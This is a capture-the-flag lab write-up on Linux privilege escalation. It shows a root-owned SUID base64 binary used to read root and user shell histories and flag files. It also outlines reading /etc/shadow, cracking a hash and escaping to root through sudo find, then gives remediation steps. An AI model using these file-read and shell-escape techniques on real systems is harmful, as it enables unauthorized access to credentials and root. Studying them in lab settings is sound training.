# Lab 10: Capstone Challenge — Comprehensive Linux Privilege Escalation

| Attribute | Details |
|---|---|
| **Lab Name** | Capstone Challenge — Comprehensive Linux Privilege Escalation |
| **Difficulty** | Hard |
| **Focus Area** | Unguided Triage, SUID Misconfiguration, Out-of-Band Artifact Reconnaissance |
| **Target OS** | CentOS Linux 7 (Core) / Linux Kernel 3.10.0-1160 (SELinux Active) |
| **Vectors** | SUID GNU Coreutils (`base64`), Shell History Leakage (`.bash_history`) |
| **Author** | Nada (01SIRIUS10) |

---

## 🎯 Goal
Execute an unguided, full-spectrum security assessment on an enterprise Linux host starting from low-privilege initial access (`leonard`). Apply the 6-Phase Triage Runbook to audit system access controls, identify architectural anomalies, leverage an Arbitrary File Read Primitive via an unconstrained SUID binary (`/usr/bin/base64`), bypass linear interactive exploitation chains, and extract both Flag 1 and Flag 2 directly from privileged system artifacts.

---

## 🧠 Concept & Architecture

### 1. The Red Team Paradigm: Interactive Shell vs. Objective Exfiltration
Traditional CTF playbooks emphasize achieving an interactive root shell through a rigid linear attack chain:

```text
Low-Priv User ──► Read /etc/shadow ──► Offline Cracking ──► Pivot User ──► Sudo Shell ──► Root Shell
```

In real-world enterprise operations, interactive root shells generate significant telemetry across modern Endpoint Detection and Response (EDR) platforms (e.g., child process anomalies from `sudo find -exec /bin/sh`). When an operator acquires an **Arbitrary File Read Primitive** executing with `EUID=0`, bypassing the intermediate stages to target operational data directly represents a stealthier, lower-noise tradecraft model known as **Living off the Land (LotL) with Minimum Footprint**.

### 2. Linux Process Credentials & Kernel Execution
In Linux, process credentials are represented within the kernel (`struct cred` in `include/linux/cred.h`):
- **Real UID (RUID):** Identifies the real user who initiated the process (`1000` for `leonard`).
- **Effective UID (EUID):** Evaluated by the kernel (`sys_open()`, `inode_permission()`) during filesystem access checks.

When a binary carries the SUID permission bit (`chmod u+s` / octal `4000`) owned by `root`:
`RUID = 1000, EUID = 0`

The kernel assigns effective root authority to the running process. When applied to GNU `base64`—a utility designed to stream and encode raw bytes without internal access control logic—the utility transforms into an unrestricted reader capable of opening any file descriptor regardless of Discretionary Access Control (DAC) file permissions.

### 3. VFS Traversal Restrictions vs. Blind Tools
Standard tools like `find / -name "flag1.txt"` fail silently when encountering restricted directories lacking execute (`x`) permissions for the searching user (`drwx------` on `/home/missy`). The kernel returns `-EACCES` (Permission Denied), which is discarded when using `2>/dev/null`. SUID binaries run with `EUID=0`, completely bypassing these directory traversal restrictions.

---

## 🔍 Enumeration

### Phase 1: Identity & Environment Baseline
Establishing initial situational awareness:

```bash
id && whoami && pwd
```
```text
uid=1000(leonard) gid=1000(leonard) groups=1000(leonard) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023
leonard
/home/leonard
```
- **Context:** The system runs CentOS 7 with SELinux active, but the session is assigned the `unconfined_t` domain, allowing full standard DAC execution without additional mandatory access restrictions.
- **Kernel & Release:**
```bash
uname -a && cat /etc/os-release
```
```text
Kernel: Linux ip-10-128-128-103 3.10.0-1160.el7.x86_64 (CentOS Linux 7 Core).
```

### Phase 2: Administrative Delegation (Sudo Audit)
Auditing sudoers delegation:

```bash
sudo -l
```
```text
Sorry, user leonard may not run sudo on ip-10-128-128-103.
```
The user `leonard` is not authorized in `/etc/sudoers`. Sudo vectors are eliminated for this account.

### Phase 3: Anomaly Hunting in Executables (SUID Audit)
Executing a full-system audit for SUID binaries:

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```
```text
16779966   40 -rwsr-xr-x   1 root     root        37360 Aug 20  2019 /usr/bin/base64
17298702   60 -rwsr-xr-x   1 root     root        61320 Sep 30  2020 /usr/bin/ksu
17512336   28 -rwsr-xr-x   1 root     root        27856 Apr  1  2020 /usr/bin/passwd
17743352   32 -rwsr-xr-x   1 root     root        32128 Sep 30  2020 /usr/bin/su
20386935  144 ---s--x--x   1 root     root       147336 Sep 30  2020 /usr/bin/sudo
...
```
- **Anomaly Detection:** While `/usr/bin/passwd` and `/usr/bin/su` are standard utilities, `/usr/bin/base64` carrying the SUID bit (`rwsr-xr-x`) owned by `root` constitutes a severe violation of the Principle of Least Privilege and introduces an Arbitrary File Read Primitive.

---

## 💥 Exploitation Workflow

### Comparative Attack Vectors
This host presents two distinct resolution paths:

```text
+-----------------------------------------------------------------------------+
|                          EXPLOITATION METHODOLOGIES                         |
+-----------------------------------------------------------------------------+
|  [Path A: Intended Linear Chain]                                            |
|  1. Read /etc/shadow using base64.                                          |
|  2. Extract user 'missy' SHA-512 hash: $6$BjOlWE21$...                      |
|  3. Crack offline via John the Ripper (rockyou.txt -> 'chocolate').         |
|  4. Switch user: su - missy.                                                |
|  5. Inspect missy's delegation: sudo -l -> (root) NOPASSWD: /usr/bin/find.  |
|  6. Escape to root shell: sudo find . -exec /bin/sh \; -quit                |
|                                                                             |
|  [Path B: The SIRIUS Lateral Bypass (Executed)]                             |
|  1. Leverage SUID base64 to read privileged history logs directly.          |
|  2. Target /root/.bash_history -> Exfiltrate inline Flag 2.                 |
|  3. Target /home/missy/.bash_history -> Locate Flag 1 path.                 |
|  4. Target /home/missy/Documents/flag1.txt -> Exfiltrate Flag 1 directly.   |
+-----------------------------------------------------------------------------+
```

### Step 1: Exfiltrating Administrative History (Flag 2)
Using `base64` with effective root privileges to read the root account's shell history:

```bash
base64 /root/.bash_history | base64 --decode
```
```text
pwd
cd ..
ls
cd ..
ls
mkdir rootflag
cd rootflag/
touch flag2.txt
echo THM-[REDACTED] > flag2.txt 
cat flag2.txt 
...
```
**Flag 2 Extracted:** `THM-[REDACTED]`

### Step 2: Reconnaissance of User Missy's Operational History
Reading `missy`'s command history to identify the location of Flag 1:

```bash
base64 /home/missy/.bash_history | base64 --decode
```
```text
ls
cd missy/
ls
cd Do
cd Documents
ls
cat flag1.txt 
su root
quit
sudo -l
find . -exec /bin/sh \; -quit
...
```
The history log reveals:
1. Flag 1 is located at `/home/missy/Documents/flag1.txt`.
2. Missy's intended escalation path was via `sudo find`.

### Step 3: Exfiltrating Flag 1
Directly targeting the discovered path using the SUID reader:

```bash
base64 /home/missy/Documents/flag1.txt | base64 --decode
```
```text
THM-[REDACTED]
```
**Flag 1 Extracted:** `THM-[REDACTED]`

---

## 🧬 Root Cause Analysis

```text
+-----------------------------------------------------------------------------+
|                          ROOT CAUSE ARCHITECTURE                            |
+-----------------------------------------------------------------------------+
|  1. Over-Privileged Core Utility:                                           |
|     Granting SUID root to /usr/bin/base64 created an unconstrained          |
|     Arbitrary File Read Primitive that bypasses DAC directory permissions.  |
|                                                                             |
|  2. Operational Security (OPSEC) Failure:                                   |
|     Administrative operators typed sensitive flag tokens directly into      |
|     the interactive shell (echo <flag> > file), allowing the unencrypted    |
|     Bash history buffer to store cleartext secrets permanently on disk.     |
|                                                                             |
|  3. Wildcard Sudo Delegation:                                               |
|     Configuring NOPASSWD execution for /usr/bin/find allowed shell breakout |
|     via the native -exec parameter.                                         |
+-----------------------------------------------------------------------------+
```

---

## 🛡️ Remediation & Hardening

### 1. Remove Unauthorized SUID Bits
Strip the SUID permission bit from general data processing utilities:
```bash
sudo chmod u-s /usr/bin/base64
```

### 2. Harden Partition Mount Options
Add the `nosuid` and `noexec` flags to user-writable partitions in `/etc/fstab`:
```text
UUID=xxxx-xxxx /home ext4 defaults,nosuid,nodev 0 2
```

### 3. Enforce Shell History Sanitization
- Configure `HISTCONTROL` in `/etc/profile` to ignore commands preceded by spaces:
```bash
export HISTCONTROL=ignorespace:erasedups
```
- Enforce restrictive file permissions on all history files:
```bash
chmod 600 /home/*/.bash_history /root/.bash_history
```

### 4. Principle of Least Privilege in Sudoers
Avoid granting sudo permissions on binaries supporting arbitrary command execution (`find`, `vim`, `less`). If execution of `find` is required, restrict arguments or utilize a dedicated script wrapper.

---

## 📝 My Lab Notes
- **Target IP:** `10.128.128.103`
- **Vulnerable Primitive:** SUID bit set on `/usr/bin/base64`.
- **Traversal Insight:** `find / -name "flag1.txt"` failed because low-privilege `leonard` lacked execute (`x`) permissions on `/home/missy`.
- **Pragmatic Bypass:** Rather than cracking Missy's password hash (`chocolate`) and exploiting `sudo find`, querying the `.bash_history` files directly yielded both flags with minimal noise.
- **Flag 1:** `THM-[REDACTED]`
- **Flag 2:** `THM-[REDACTED]`

---

## 💡 Key Takeaways
1. **Primitives Dictate Strategy:** An Arbitrary File Read Primitive is often sufficient to achieve mission objectives without escalating to an interactive shell.
2. **Bash History as an Intelligence Source:** Unsanitized command histories are high-value reconnaissance targets during internal assessments.
3. **Defense-in-Depth:** Robust security requires combining Least Privilege (no unnecessary SUID), strict storage mount options (`nosuid`), and operational hygiene (preventing cleartext secrets in command arguments).

---

## 🧭 Navigation
- ⬅️ Previous Lab: [09-nfs-root-squashing.md](09-nfs-root-squashing.md)
- 🏠 Privilege Escalation Home: [README.md](README.md)
